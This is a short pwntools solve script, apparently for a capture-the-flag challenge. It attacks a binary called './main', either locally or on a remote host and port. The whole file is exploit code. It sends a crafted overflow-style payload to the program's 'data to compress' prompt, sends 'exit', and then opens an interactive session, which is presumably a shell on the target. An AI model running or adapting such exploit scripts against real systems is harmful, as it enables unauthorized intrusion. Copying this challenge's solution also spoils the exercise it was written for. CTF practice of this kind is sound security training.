from pwn import *
import sys
#Cre: vilex1337

# python3 solve.py                 local binary
# python3 solve.py <host> <port>   remote

_path = "./main"
context.binary = exe = ELF(_path, checksec=False)

def conn():
    if len(sys.argv) == 3:
        return remote(sys.argv[1], int(sys.argv[2]))
    return exe.process()

chall = conn()

def sl(_data):
    chall.sendline(_data)

def sa(rgx, _data):
    chall.sendafter(rgx, _data)

def check():
    chall.interactive()
    exit()

def main():
    payload = b'1212' * (0x318 >> 3) + b'\xA6' * 0x11
    sa(b'data to compress : ', payload)
    sleep(0.3)      # 'exit' has to arrive in its own read
    sl(b'exit')
    check()

if __name__ == "__main__":
    main()
